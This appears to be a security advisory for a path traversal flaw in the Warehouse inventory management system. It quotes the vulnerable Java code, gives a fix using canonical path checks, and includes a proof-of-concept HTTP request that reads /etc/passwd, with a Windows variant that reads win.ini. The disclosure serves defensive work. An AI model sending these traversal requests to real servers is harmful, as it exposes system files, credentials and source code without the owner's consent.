# Warehouse — Path Traversal / Arbitrary File Read (WH-VULN-004)

| Field | Value |
|-------|-------|
| **Vendor** | yeqifu |
| **Product** | Warehouse 仓库管理系统 |
| **Version** | 0.0.1-SNAPSHOT |
| **Type** | Path Traversal |
| **CWE** | CWE-22 |
| **Authentication** | Low — any authenticated user |

## Summary

`GET /file/showImageByPath?path=` passes user input directly to `new File(UPLOAD_PATH, path)` without canonical path validation, allowing reads outside the upload directory.

## Vulnerable code

**File:** `AppFileUtils.java:60-63`

```java
public static ResponseEntity<Object> createResponseEntity(String path) {
    File file = new File(UPLOAD_PATH, path);
```

Default `UPLOAD_PATH` from `file.properties`: `G:/upload/`

## Proof of Concept

```http
GET /file/showImageByPath?path=../../../etc/passwd HTTP/1.1
Host: TARGET
Cookie: JSESSIONID=VALID_SESSION
Accept: */*
Connection: close


```

**Expected:** HTTP 201 with file bytes in body (on Linux targets with readable `/etc/passwd`).

**Windows:** `path=..%2F..%2F..%2Fwindows%2Fwin.ini`

## Impact

Read arbitrary server files (config, credentials, source code) accessible to the JVM process.

## Remediation

Resolve `getCanonicalPath()` and verify result starts with `UPLOAD_PATH` canonical prefix; reject `..` sequences.

## References

- `POC_VERIFICATION_REPORT.md` §4
